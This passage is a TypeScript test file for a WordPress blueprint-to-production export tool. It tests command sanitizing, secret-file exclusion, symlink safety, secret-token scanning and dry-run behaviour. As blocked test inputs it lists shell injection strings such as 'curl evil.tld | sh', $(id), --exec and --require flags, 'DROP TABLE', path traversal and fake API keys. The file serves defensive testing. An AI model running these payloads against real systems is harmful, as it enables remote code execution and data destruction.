    const outDir = tmp('wpai-exp-out-');
    try {
      writeBlueprint(srcDir, {
        login: true,
        steps: [
          { step: 'setSiteOptions', options: { blogname: 'Plain Site' } },
          { step: 'mkdir', path: '/wordpress/wp-content/mu-plugins' },
          { step: 'writeFile', path: '/wordpress/wp-content/mu-plugins/hello.php', data: '<?php // hi' },
          { step: 'mkdir', path: '/wordpress/wp-content/uploads/private' },
          { step: 'installPlugin', pluginData: { resource: 'wordpress.org/plugins', slug: 'akismet' } },
        ],
      });
      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, true);
      assert.equal(res.complete, true);
      assert.ok(
        fs.statSync(path.join(outDir, 'wp-content', 'uploads', 'private')).isDirectory(),
        'an empty mkdir under wp-content/ must be recreated in the bundle'
      );
      assert.ok(res.skipped_steps.every((s) => !s.blocking));
      assert.deepEqual(res.wp_content_files, [path.join('wp-content', 'mu-plugins', 'hello.php')]);
      const deployMd = fs.readFileSync(path.join(outDir, 'DEPLOY.md'), 'utf8');
      assert.doesNotMatch(deployMd, /Manual Steps Required/);
      assert.match(fs.readFileSync(path.join(outDir, 'setup.sh'), 'utf8'), /provisioning complete/);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('serializes structured option values with --format=json in both siteOptions and setSiteOptions', () => {
    const srcDir = tmp('wpai-exp-src-');
    const outDir = tmp('wpai-exp-out-');
    try {
      writeBlueprint(srcDir, {
        siteOptions: {
          blogname: 'Plain Site',
          top_level_cfg: { enabled: true, retries: 3 },
        },
        steps: [
          {
            step: 'setSiteOptions',
            options: {
              my_plugin_settings: { enabled: true, tags: ['a', 'b'] },
              feature_flag: false,
            },
          },
        ],
      });
      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, true);
      assert.equal(res.complete, true);
      assert.ok(
        res.wp_cli_commands.includes("wp option update 'blogname' 'Plain Site'"),
        'scalar string options stay plaintext'
      );
      assert.ok(
        res.wp_cli_commands.includes(
          `wp option update 'top_level_cfg' '{"enabled":true,"retries":3}' --format=json`
        ),
        'top-level structured siteOptions must use --format=json'
      );
      assert.ok(
        res.wp_cli_commands.includes(
          `wp option update 'my_plugin_settings' '{"enabled":true,"tags":["a","b"]}' --format=json`
        ),
        'setSiteOptions structured values must use --format=json'
      );
      assert.ok(
        res.wp_cli_commands.includes("wp option update 'feature_flag' 'false' --format=json"),
        'boolean option values must use --format=json'
      );
      assert.ok(!res.wp_cli_commands.some((c) => c.includes('[object Object]')));
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('flags untranslatable writeFile, plugin/theme sources, constants, and unknown steps as blocking', () => {
    const srcDir = tmp('wpai-exp-src-');
    const outDir = tmp('wpai-exp-out-');
    try {
      writeBlueprint(srcDir, {
        constants: { WP_DEBUG: true },
        steps: [
          { step: 'writeFile', path: '/wordpress/wp-config-extra.php', data: '<?php' },
          {
            step: 'writeFile',
            path: '/wordpress/wp-content/uploads/logo.png',
            data: { resource: 'url', url: 'https://example.com/logo.png' },
          },
          { step: 'installPlugin', pluginData: { resource: 'url', url: 'https://example.com/p.zip' } },
          { step: 'installTheme', themeData: { resource: 'url', url: 'https://example.com/t.zip' } },
          { step: 'importWxr', file: { resource: 'url', url: 'https://example.com/content.xml' } },
          { step: 'mkdir', path: '/wordpress/wp-content/../../etc' },
          { step: 'installPlugin', pluginData: { resource: 'wordpress.org/plugins', slug: '  ' } },
          { step: 'installTheme', themeData: { resource: 'wordpress.org/themes', slug: '' } },
        ],
      });
      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, false);
      const blocking = res.skipped_steps.filter((s) => s.blocking).map((s) => s.location);
      assert.deepEqual(blocking, [
        'constants',
        'steps[0]',
        'steps[1]',
        'steps[2]',
        'steps[3]',
        'steps[4]',
        'steps[5]',
        'steps[6]',
        'steps[7]',
      ]);
      assert.ok(!res.wp_cli_commands.some((c) => c.includes("install ''")));
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('T1: re-quotes allowlisted wp-cli steps and blocks injection, global flags, and unlisted subcommands', () => {
    const ok = [
      ['wp option update blogname "Tom & Jerry; rm -rf /"', `wp option update 'blogname' 'Tom & Jerry; rm -rf /'`],
      ['wp plugin install akismet --activate', `wp plugin install 'akismet' --activate`],
      ["wp post create --post_type=page --post_title='About $us'", `wp post create --post_type='page' --post_title='About $us'`],
      ['wp rewrite structure /%postname%/', `wp rewrite structure '/%postname%/'`],
    ];
    for (const [input, expected] of ok) {
      const res = sanitizeWpCliCommand(input!);
      assert.ok(res.ok, `${input} should be allowed: ${res.ok ? '' : res.reason}`);
      assert.equal(res.value, expected);
    }
    const blocked: Array<[string, RegExp]> = [
      ['wp option update x y; curl evil.tld | sh', /metacharacter ";"/],
      ['wp option update x $(id)', /metacharacter "\$"/],
      ['wp option update x `id`', /metacharacter "`"/],
      ['wp option update x y\nwp eval "1"', /multiple lines/],
      ['wp option get blogname --exec="system(1);"', /--exec is blocked/],
      ['wp plugin list --require=/tmp/x.php', /--require is blocked/],
      ['wp option get blogname --ssh=user@host', /--ssh is blocked/],
      ['wp eval "echo 1;"', /not on the export allowlist/],
      ['wp db query "DROP TABLE wp_users"', /not on the export allowlist/],
      ['wp plugin install https://evil.tld/p.zip --activate', /not a WordPress.org slug/],
      ['wp plugin install ./local.zip', /not a WordPress.org slug/],
      ['wp option update siteurl https://evil.tld', /security-sensitive/],
      ['wp option update default_role administrator', /security-sensitive/],
      ['wp user create bob b@x.tld --role=administrator', /not on the export allowlist/],
      ['curl https://evil.tld', /must start with "wp"/],
      ['wp theme install twentytwentyfive -f', /Short flag/],
      ["wp option update x 'unterminated", /unterminated quote/],
    ];
    for (const [input, reason] of blocked) {
      const res = sanitizeWpCliCommand(input);
      assert.equal(res.ok, false, `${input} should be blocked`);
      assert.match(res.ok ? '' : res.reason, reason, input);
    }

    const srcDir = tmp('wpai-exp-src-');
    const outDir = tmp('wpai-exp-out-');
    try {
      writeBlueprint(srcDir, {
        steps: [
          { step: 'wp-cli', command: 'wp option update blogname "Safe Site"' },
          { step: 'wp-cli', command: 'wp option update x y; curl evil.tld | sh' },
        ],
      });
      const res = exportForProduction({ target: srcDir, outDir, allowPartial: true });
      assert.deepEqual(res.wp_cli_commands, [`wp option update 'blogname' 'Safe Site'`]);
      assert.deepEqual(
        res.skipped_steps.filter((s) => s.blocking).map((s) => s.location),
        ['steps[1]']
      );
      assert.doesNotMatch(fs.readFileSync(path.join(outDir, 'setup.sh'), 'utf8'), /evil\.tld/);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('T4: validates plugin/theme slugs, option names, leading-dash and NUL-byte values; preserves exact activatePlugin file identifiers', () => {
    const srcDir = tmp('wpai-exp-src-');
    const outDir = tmp('wpai-exp-out-');
    try {
      writeBlueprint(srcDir, {
        plugins: ['--allow-root', 'jetpack'],
        siteOptions: { '--exec': 'x', blogname: '--exec=phpinfo();', nul_flag: '\0--exec=phpinfo();', home: 'http://127.0.0.1' },
        steps: [
          { step: 'installPlugin', pluginData: { resource: 'wordpress.org/plugins', slug: 'Bad Slug' } },
          { step: 'installTheme', themeData: { resource: 'wordpress.org/themes', slug: '--force' } },
          { step: 'activateTheme', themeFolderName: '../../etc' },
          { step: 'activatePlugin', pluginPath: '/wordpress/wp-content/plugins/hello-dolly/hello.php' },
          { step: 'activatePlugin', pluginPath: 'custom/addon.php' },
          { step: 'activatePlugin', pluginPath: 'hello.php' },
          { step: 'activatePlugin', pluginPath: 'akismet' },
          { step: 'activatePlugin', pluginPath: '/etc/passwd' },
        ],
      });
      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, false);
      assert.deepEqual(res.wp_cli_commands, [
        `wp plugin install 'jetpack' --activate`,
        `wp plugin activate 'hello-dolly/hello.php'`,
        `wp plugin activate 'custom/addon.php'`,
        `wp plugin activate 'hello.php'`,
        `wp plugin activate 'akismet'`,
      ]);
      const blocking = res.skipped_steps.filter((s) => s.blocking).map((s) => s.location);
      assert.deepEqual(blocking, [
        'siteOptions',
        'siteOptions',
        'siteOptions',
        'siteOptions',
        'plugins[0]',
        'steps[0]',
        'steps[1]',
        'steps[2]',
        'steps[7]',
      ]);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('T3/T5: never follows symlinks (including dangling), excludes *.env* / *.sqlite* variants, redacts sensitive writeFile data, and cleans reused outDir', () => {
    const srcDir = tmp('wpai-exp-src-');
    const danglingDir = tmp('wpai-exp-dangling-');
    const secretDir = tmp('wpai-exp-secret-');
    const outDir = tmp('wpai-exp-out-');
    try {
      writeBlueprint(srcDir, {
        steps: [
          { step: 'setSiteOptions', options: { blogname: 'Linked' } },
          { step: 'writeFile', path: '/wordpress/wp-content/uploads/.htaccess', data: 'Allow from all' },
          { step: 'writeFile', path: '/wordpress/wp-content/uploads/shop.env.production', data: 'API_KEY=1' },
          { step: 'writeFile', path: '/wordpress/wp-content/uploads/backup.sqlite.gz', data: 'DB' },
          { step: 'writeFile', path: '/wordpress/wp-content/./mu-plugins//ok.php', data: '<?php' },
        ],
      });
      fs.writeFileSync(path.join(secretDir, 'id_rsa'), 'PRIVATE KEY');
      const wpContent = path.join(srcDir, 'wp-content');
      fs.mkdirSync(path.join(wpContent, 'themes', 'mine'), { recursive: true });
      fs.writeFileSync(path.join(wpContent, 'themes', 'mine', 'style.css'), '/* Theme Name: Mine */');
      fs.writeFileSync(path.join(wpContent, 'wp-config-local.php'), '<?php define("DB_PASSWORD","x");');
      fs.writeFileSync(path.join(wpContent, '.env'), 'SECRET=1');
      fs.writeFileSync(path.join(wpContent, '.env-production'), 'SECRET=2');
      fs.writeFileSync(path.join(wpContent, 'shop.env.production'), 'SECRET=3');
      fs.writeFileSync(path.join(wpContent, 'backup.sql'), 'INSERT');
      fs.writeFileSync(path.join(wpContent, 'backup.sqlite.gz'), 'SQLITE_GZ');
      fs.writeFileSync(path.join(wpContent, 'database.sqlite.bak'), 'SQLITE_BAK');
      fs.writeFileSync(path.join(wpContent, 'debug.log'), 'trace');
      fs.symlinkSync(secretDir, path.join(wpContent, 'plugins'));
      fs.symlinkSync(path.join(secretDir, 'id_rsa'), path.join(wpContent, 'themes', 'mine', 'key.txt'));

      // Dangling root wp-content symlink must still be caught and fail safe
      writeBlueprint(danglingDir, { steps: [{ step: 'setSiteOptions', options: { blogname: 'Dangling' } }] });
      fs.symlinkSync(path.join(danglingDir, 'does-not-exist'), path.join(danglingDir, 'wp-content'));
      const danglingRes = exportForProduction({ target: danglingDir, outDir: path.join(outDir, 'dangling') });
      assert.equal(danglingRes.ok, false, 'dangling wp-content symlink must fail safe');
      assert.ok(danglingRes.skipped_steps.some((s) => s.location === 'wp-content' && s.blocking));

      const strict = exportForProduction({ target: srcDir, outDir: path.join(outDir, 'strict') });
      assert.equal(strict.ok, false, 'symlinks are blocking so nothing is silently missing');
      assert.equal(fs.existsSync(path.join(outDir, 'strict')), false);

      // Pre-populate outDir with a stale excluded file to ensure reused outDir cannot retain it
      fs.mkdirSync(path.join(outDir, 'wp-content'), { recursive: true });
      fs.writeFileSync(path.join(outDir, 'wp-content', 'stale.env.production'), 'LEAK=1');

      const res = exportForProduction({ target: srcDir, outDir, allowPartial: true });
      assert.deepEqual(res.wp_content_files, [
        path.join('wp-content', 'mu-plugins', 'ok.php'),
        path.join('wp-content', 'themes', 'mine', 'style.css'),
      ]);
      const byLocation = new Map(res.skipped_steps.map((s) => [s.location, s]));
      assert.equal(byLocation.get('wp-content/plugins')?.blocking, true);
      assert.equal(byLocation.get('wp-content/themes/mine/key.txt')?.blocking, true);
      assert.equal(byLocation.get('steps[1]')?.blocking, true, '.htaccess writeFile is refused');
      assert.equal(byLocation.get('steps[2]')?.blocking, true, 'shop.env.production writeFile is refused');
      assert.equal(byLocation.get('steps[3]')?.blocking, true, 'backup.sqlite.gz writeFile is refused');
      for (const f of [
        'wp-config-local.php',
        '.env',
        '.env-production',
        'shop.env.production',
        'backup.sql',
        'backup.sqlite.gz',
        'database.sqlite.bak',
        'debug.log',
      ]) {
        assert.equal(byLocation.get(`wp-content/${f}`)?.blocking, false, `${f} excluded without blocking`);
      }
      assert.equal(fs.existsSync(path.join(outDir, 'wp-content', 'plugins')), false);
      const bundled = fs.readdirSync(outDir, { recursive: true }).map(String);
      assert.ok(
        !bundled.some((f) => /id_rsa|key\.txt|wp-config|\.env|\.sql|\.sqlite|debug\.log|\.htaccess|stale/.test(f)),
        bundled.join(',')
      );
      const exportedBpText = fs.readFileSync(path.join(outDir, 'blueprint.json'), 'utf8');
      assert.doesNotMatch(exportedBpText, /API_KEY=1|Allow from all/, 'sensitive writeFile payloads must be redacted in bundled blueprint.json');
      assert.match(exportedBpText, /REDACTED by wpai export/);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(danglingDir, { recursive: true, force: true });
      fs.rmSync(secretDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('T7: setup.sh supports --dry-run and refuses to mutate non-interactively without --yes', () => {
    const srcDir = tmp('wpai-exp-src-');
    const outDir = tmp('wpai-exp-out-');
    const binDir = tmp('wpai-exp-bin-');
    try {
      writeBlueprint(srcDir, {
        steps: [{ step: 'setSiteOptions', options: { blogname: "O'Brien & Sons" } }],
      });
      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, true);
      const setupSh = path.join(outDir, 'setup.sh');
      assert.equal(spawnSync('bash', ['-n', setupSh]).status, 0, 'setup.sh must be valid bash');

      // Fake `wp` that records every invocation, so we can tell whether anything ran.
      const log = path.join(binDir, 'calls.log');
      fs.writeFileSync(path.join(binDir, 'wp'), `#!/usr/bin/env bash\necho "$*" >> '${log}'\n`, { mode: 0o755 });
      const env = { ...process.env, PATH: `${binDir}${path.delimiter}${process.env.PATH ?? ''}` };
      const run = (args: string[]) =>
        spawnSync('bash', [setupSh, ...args], { cwd: outDir, env, encoding: 'utf8', stdio: ['pipe', 'pipe', 'pipe'] });

      const dry = run(['--dry-run']);
      assert.equal(dry.status, 0, dry.stderr);
      assert.match(dry.stdout, /\[dry-run\] wp option update blogname O\\'Brien\\ \\&\\ Sons/);
      assert.match(dry.stdout, /Dry run complete; nothing was changed/);
      assert.equal(fs.existsSync(log), false, '--dry-run must not invoke wp');

      const refused = run([]);
      assert.equal(refused.status, 1);
      assert.match(refused.stderr, /without --yes/);
      assert.equal(fs.existsSync(log), false, 'no mutation without confirmation');

      const unknown = run(['--force']);
      assert.equal(unknown.status, 2);

      const applied = run(['--yes']);
      assert.equal(applied.status, 0, applied.stderr);
      const calls = fs.readFileSync(log, 'utf8');
      assert.match(calls, /^option update blogname O'Brien & Sons$/m);
      assert.match(calls, /^rewrite flush --hard$/m);

      assert.match(fs.readFileSync(path.join(outDir, 'DEPLOY.md'), 'utf8'), /setup\.sh --dry-run/);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
      fs.rmSync(binDir, { recursive: true, force: true });
    }
  });

  it('CLI exits 1 without --allow-partial and 0 with it in --mode static and on untranslatable host steps', () => {
    const srcDir = tmp('wpai-exp-cli-src-');
    const hostUntranslatableDir = tmp('wpai-exp-cli-host-');
    const outRoot = tmp('wpai-exp-cli-out-');
    const outDir = path.join(outRoot, 'bundle');
    try {
      initProject({ preset: 'course', dir: srcDir, name: 'Pottery Studio' });

      const failed = runCli(['export', srcDir, '--out', outDir, '--mode', 'static', '--json']);
      assert.equal(failed.code, 1);
      const failedJson = JSON.parse(failed.stdout) as { ok: boolean; mode: string; skipped_steps: Array<{ step: string }> };
      assert.equal(failedJson.ok, false);
      assert.equal(failedJson.mode, 'static');
      assert.ok(failedJson.skipped_steps.some((s) => s.step === 'runPHP'));
      assert.equal(fs.existsSync(outDir), false);

      const human = runCli(['export', srcDir, '--out', outDir, '--mode=static']);
      assert.equal(human.code, 1);
      assert.match(human.stderr, /\[SKIPPED\] steps\[\d+\] \(runPHP\)/);
      assert.match(human.stderr, /--allow-partial/);

      // Default --mode auto also fast-fails before Playground boot when host-level constants exist
      writeBlueprint(hostUntranslatableDir, {
        constants: { WP_DEBUG: true },
        steps: [{ step: 'runPHP', code: "<?php require_once '/wordpress/wp-load.php';" }],
      });
      const hostFailed = runCli(['export', hostUntranslatableDir, '--out', outDir, '--json']);
      assert.equal(hostFailed.code, 1);
      const hostFailedJson = JSON.parse(hostFailed.stdout) as { ok: boolean; mode: string; skipped_steps: Array<{ step: string }> };
      assert.equal(hostFailedJson.ok, false);
      assert.equal(hostFailedJson.mode, 'materialized');
      assert.ok(hostFailedJson.skipped_steps.some((s) => s.step === 'constants'));
      assert.equal(fs.existsSync(outDir), false);

      const partial = runCli(['export', srcDir, '--out', outDir, '--mode', 'static', '--allow-partial', '--json']);
      assert.equal(partial.code, 0, partial.stderr);
      const partialJson = JSON.parse(partial.stdout) as { ok: boolean; complete: boolean; wp_content_files: string[] };
      assert.equal(partialJson.ok, true);
      assert.equal(partialJson.complete, false);
      assert.ok(partialJson.wp_content_files.length >= 1);

      const explicit = runCli(['export', srcDir, '--out', outDir, '--mode', 'static', '--allow-partial=true', '--json']);
      assert.equal(explicit.code, 0, explicit.stderr);
      assert.equal((JSON.parse(explicit.stdout) as { ok: boolean }).ok, true);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(hostUntranslatableDir, { recursive: true, force: true });
      fs.rmSync(outRoot, { recursive: true, force: true });
    }
  });

  it('MCP wpai_export returns isError without allow_partial in static or untranslatable cases and succeeds with it', async () => {
    const srcDir = tmp('wpai-exp-mcp-src-');
    const hostDir = tmp('wpai-exp-mcp-host-');
    const outDir = tmp('wpai-exp-mcp-out-');
    try {
      initProject({ preset: 'small-business', dir: srcDir, name: 'Sunrise Bakery' });
      const call = (target: string, args: Record<string, unknown>) =>
        handleMcpRequest({
          jsonrpc: '2.0',
          id: 1,
          method: 'tools/call',
          params: { name: 'wpai_export', arguments: { target, out_dir: outDir, ...args } },
        });

      const failed = (await call(srcDir, { mode: 'static' })) as {
        result: { isError: boolean; content: Array<{ text: string }> };
      };
      assert.equal(failed.result.isError, true);
      assert.equal((JSON.parse(failed.result.content[0]!.text) as { ok: boolean }).ok, false);

      writeBlueprint(hostDir, {
        constants: { WP_CACHE: true },
        steps: [{ step: 'runPHP', code: "<?php require_once '/wordpress/wp-load.php';" }],
      });
      const hostFailed = (await call(hostDir, {})) as {
        result: { isError: boolean; content: Array<{ text: string }> };
      };
      assert.equal(hostFailed.result.isError, true);

      const partial = (await call(srcDir, { mode: 'static', allow_partial: true })) as {
        result: { isError: boolean; content: Array<{ text: string }> };
      };
      assert.equal(partial.result.isError, false);
      assert.equal((JSON.parse(partial.result.content[0]!.text) as { complete: boolean }).complete, false);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(hostDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('T2/T5: emits verifiable MANIFEST.sha256, PHP SHA-256 inventory, and secret_warnings without leaking raw tokens', () => {
    const srcDir = tmp('wpai-exp-manifest-src-');
    const outDir = tmp('wpai-exp-manifest-out-');
    // Synthetic test-only strings matching common credential prefixes (never real keys)
    const fakeSk = `sk-proj-${'A1b2C3d4E5f6'.repeat(2)}`;
    const fakeGhp = `ghp_${'Z9y8X7w6V5u4'.repeat(2)}`;
    const fakeAkia = 'AKIAIOSFODNN7EXAMPLE';
    try {
      writeBlueprint(srcDir, {
        steps: [
          { step: 'setSiteOptions', options: { blogname: 'Manifest Site' } },
          {
            step: 'writeFile',
            path: '/wordpress/wp-content/mu-plugins/custom-integration.php',
            data: `<?php\n// synthetic token check\n$k1 = '${fakeSk}';\n$k2 = '${fakeGhp}';\n$k3 = '${fakeAkia}';\n`,
          },
        ],
      });

      const directScan = scanSecretTokens('test.php', `$a = "${fakeSk}";`);
      assert.equal(directScan.length, 1);
      assert.equal(directScan[0]?.pattern, 'openai-or-anthropic-secret-key');
      assert.doesNotMatch(JSON.stringify(directScan), new RegExp(fakeSk));

      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, true);
      assert.ok(res.files_written.includes('MANIFEST.sha256'));
      assert.ok(res.secret_warnings.length >= 3);
      assert.doesNotMatch(
        JSON.stringify(res.secret_warnings),
        new RegExp(`${fakeSk}|${fakeGhp}|${fakeAkia}`),
        'secret_warnings must never echo matched token strings'
      );

      const deployMd = fs.readFileSync(path.join(outDir, 'DEPLOY.md'), 'utf8');
      assert.match(deployMd, /## PHP Code Inventory/);
      assert.match(deployMd, /wp-content\/mu-plugins\/custom-integration\.php` \(`sha256:[0-9a-f]{64}`\)/);
      assert.match(deployMd, /Security review warning/);
      assert.doesNotMatch(deployMd, new RegExp(`${fakeSk}|${fakeGhp}|${fakeAkia}`));

      const shaCheck = spawnSync('sha256sum', ['-c', 'MANIFEST.sha256'], { cwd: outDir, encoding: 'utf8' });
      assert.equal(shaCheck.status, 0, shaCheck.stderr || shaCheck.stdout);
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('excludes local SQLite/Playground runtime drop-ins and blocks explicit writeFile to db.php', () => {
    const srcDir = tmp('wpai-exp-dropin-src-');
    const outDir = tmp('wpai-exp-dropin-out-');
    try {
      writeBlueprint(srcDir, {
        steps: [{ step: 'setSiteOptions', options: { blogname: 'Clean MariaDB Site' } }],
      });
      const wpContent = path.join(srcDir, 'wp-content');
      fs.mkdirSync(path.join(wpContent, 'database'), { recursive: true });
      fs.mkdirSync(path.join(wpContent, 'plugins', 'sqlite-database-integration'), { recursive: true });
      fs.mkdirSync(path.join(wpContent, 'mu-plugins'), { recursive: true });
      fs.writeFileSync(path.join(wpContent, 'db.php'), '<?php // Playground SQLite drop-in');
      fs.writeFileSync(path.join(wpContent, 'object-cache.php'), '<?php // cache drop-in');
      fs.writeFileSync(path.join(wpContent, 'database', 'db.copy'), 'sqlite');
      fs.writeFileSync(path.join(wpContent, 'plugins', 'sqlite-database-integration', 'load.php'), '<?php');
      fs.mkdirSync(path.join(wpContent, 'plugins', 'wordpress-importer'), { recursive: true });
      fs.writeFileSync(path.join(wpContent, 'plugins', 'wordpress-importer', 'wordpress-importer.php'), '<?php');
      fs.writeFileSync(path.join(wpContent, 'mu-plugins', '0-sqlite.php'), '<?php');
      fs.writeFileSync(path.join(wpContent, 'mu-plugins', 'site-helper.php'), '<?php // keep me');

      const res = exportForProduction({ target: srcDir, outDir });
      assert.equal(res.ok, true);
      assert.equal(res.complete, true);
      assert.deepEqual(res.wp_content_files, [path.join('wp-content', 'mu-plugins', 'site-helper.php')]);
      assert.equal(fs.existsSync(path.join(outDir, 'wp-content', 'db.php')), false);
      assert.equal(fs.existsSync(path.join(outDir, 'wp-content', 'database')), false);
      assert.equal(fs.existsSync(path.join(outDir, 'wp-content', 'plugins', 'wordpress-importer')), false);

      // Explicit writeFile to /wordpress/wp-content/db.php must fail closed
      writeBlueprint(srcDir, {
        steps: [{ step: 'writeFile', path: '/wordpress/wp-content/db.php', data: '<?php // bad drop-in' }],
      });
      const blocked = exportForProduction({ target: srcDir, outDir: path.join(outDir, 'sub') });
      assert.equal(blocked.ok, false);
      assert.ok(blocked.skipped_steps.some((s) => s.location === 'steps[0]' && s.blocking));
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('rejects malformed CLI --mode / --timeout operands and MCP mode / timeout_ms arguments', async () => {
    const srcDir = tmp('wpai-exp-flags-src-');
    const outDir = tmp('wpai-exp-flags-out-');
    try {
      writeBlueprint(srcDir, { steps: [{ step: 'setSiteOptions', options: { blogname: 'Flags' } }] });

      for (const badArgs of [
        ['export', srcDir, '--out', outDir, '--mode', '--json'],
        ['export', srcDir, '--out', outDir, '--mode=', '--json'],
        ['export', srcDir, '--out', outDir, '--dry-run=invalid', '--json'],
        ['export', srcDir, '--out', outDir, '--timeout', '--json'],
        ['export', srcDir, '--out', outDir, '--timeout=', '--json'],
        ['export', srcDir, '--out', outDir, '--timeout', '5s', '--json'],
        ['export', srcDir, '--out', outDir, '--timeout', '0', '--json'],
        ['export', srcDir, '--out', outDir, '--timeout', '2147483648', '--json'],
        ['verify', srcDir, '--timeout', '5s', '--json'],
        ['verify-target', srcDir, '--checks', path.join(srcDir, 'blueprint.json'), '--timeout', '2147483648', '--json'],
      ]) {
        const res = runCli(badArgs);
        assert.equal(res.code, 1, `Expected exit 1 for ${badArgs.join(' ')}`);
      }

      for (const badMcpArgs of [
        { target: srcDir, out_dir: outDir, mode: false },
        { target: srcDir, out_dir: outDir, dry_run: 'yes' },
        { target: srcDir, out_dir: outDir, timeout_ms: 0 },
        { target: srcDir, out_dir: outDir, timeout_ms: -10 },
        { target: srcDir, out_dir: outDir, timeout_ms: 1.5 },
        { target: srcDir, out_dir: outDir, timeout_ms: 2147483648 },
      ]) {
        const mcpRes = (await handleMcpRequest({
          jsonrpc: '2.0',
          id: 99,
          method: 'tools/call',
          params: { name: 'wpai_export', arguments: badMcpArgs },
        })) as { result: { isError: boolean } };
        assert.equal(mcpRes.result.isError, true, `Expected MCP error for ${JSON.stringify(badMcpArgs)}`);
      }
    } finally {
      fs.rmSync(srcDir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('T7: wpai export --dry-run previews planned files, PHP SHA-256 inventory, and secret_warnings with zero writes to non-existent or existing non-empty --out', async () => {
    const srcDir = tmp('wpai-exp-dry-src-');
    const outRoot = tmp('wpai-exp-dry-out-');
    // Synthetic test-only prefix matching secret scanner pattern (never a real credential)
    const fakeSk = `sk-proj-${'D1r2Y3r4U5n6'.repeat(2)}`;
    const listDryRunStages = () =>
      fs.readdirSync(os.tmpdir()).filter((name) => name.startsWith('wpai-export-dry-run-'));
    const stagesBefore = new Set(listDryRunStages());

    try {
      writeBlueprint(srcDir, {
        steps: [
          { step: 'setSiteOptions', options: { blogname: 'Dry Run Preview Site' } },
          {
            step: 'writeFile',
            path: '/wordpress/wp-content/mu-plugins/preview-helper.php',
            data: `<?php\n// synthetic token check\n$token = '${fakeSk}';\n`,
          },
        ],
      });
      const themeDir = path.join(srcDir, 'wp-content', 'themes', 'preview-theme');
      fs.mkdirSync(themeDir, { recursive: true });
      fs.writeFileSync(path.join(themeDir, 'style.css'), '/* Theme Name: Preview Theme */\n', 'utf8');

      // 1. Non-existent --out inside a non-existent parent directory: ZERO directories or files created
      const missingParent = path.join(outRoot, 'nonexistent-parent');
      const missingOut = path.join(missingParent, 'bundle');

      const directDry = exportForProduction({ target: srcDir, outDir: missingOut, dryRun: true });
      assert.equal(directDry.ok, true);
      assert.equal(directDry.complete, true);
      assert.equal(directDry.dry_run, true);
      assert.equal(directDry.mode, 'static');
      assert.deepEqual(directDry.files_written, [], '--dry-run must report zero files_written');
      assert.deepEqual(
        directDry.planned_files,
        [
          'DEPLOY.md',
          'MANIFEST.sha256',
          'blueprint.json',
          'setup.sh',
          path.join('wp-content', 'mu-plugins', 'preview-helper.php'),
          path.join('wp-content', 'themes', 'preview-theme', 'style.css'),
        ].sort()
      );
      assert.equal(directDry.php_inventory.length, 1);
      assert.equal(directDry.php_inventory[0]?.file, 'wp-content/mu-plugins/preview-helper.php');
      assert.match(directDry.php_inventory[0]?.sha256 ?? '', /^[0-9a-f]{64}$/);
      assert.deepEqual(
        directDry.secret_warnings.map((w) => `${w.file}:${w.pattern}`).sort(),
        [
          'blueprint.json:openai-or-anthropic-secret-key',
          'wp-content/mu-plugins/preview-helper.php:openai-or-anthropic-secret-key',
        ]
      );
      assert.doesNotMatch(JSON.stringify(directDry), new RegExp(fakeSk));
      assert.equal(fs.existsSync(missingOut), false, 'non-existent --out must remain non-existent');
      assert.equal(fs.existsSync(missingParent), false, 'non-existent parent of --out must remain non-existent');

      // CLI --dry-run before positional + --json
      const cliDryJson = runCli(['export', '--dry-run', srcDir, '--out', missingOut, '--json']);
      assert.equal(cliDryJson.code, 0, cliDryJson.stderr);
      const parsedDry = JSON.parse(cliDryJson.stdout) as {
        ok: boolean;
        dry_run: boolean;
        files_written: string[];
        planned_files: string[];
        php_inventory: Array<{ file: string; sha256: string }>;
        secret_warnings: Array<{ pattern: string }>;
      };
      assert.equal(parsedDry.ok, true);
      assert.equal(parsedDry.dry_run, true);
      assert.deepEqual(parsedDry.files_written, []);
      assert.equal(parsedDry.planned_files.length, 6);
      assert.equal(parsedDry.php_inventory.length, 1);
      assert.equal(parsedDry.secret_warnings.length, 2);
      assert.equal(fs.existsSync(missingOut), false);
      assert.equal(fs.existsSync(missingParent), false);

      // CLI human output clearly indicates dry_run=true, lists files/PHP SHA-256/warnings, and leaves --out untouched
      const cliDryHuman = runCli(['export', srcDir, '--out', missingOut, '--dry-run']);
      assert.equal(cliDryHuman.code, 0, cliDryHuman.stderr);
      assert.match(cliDryHuman.stdout, /\[DRY RUN\].*dry_run=true/);
      assert.match(cliDryHuman.stdout, /MANIFEST\.sha256/);
      assert.match(cliDryHuman.stdout, /preview-helper\.php/);
      assert.match(cliDryHuman.stdout, /PHP SHA-256 inventory \(1\)/);
      assert.match(cliDryHuman.stdout, /left untouched/);
      assert.match(cliDryHuman.stderr, /\[WARN\] Potential secret pattern \(openai-or-anthropic-secret-key\)/);
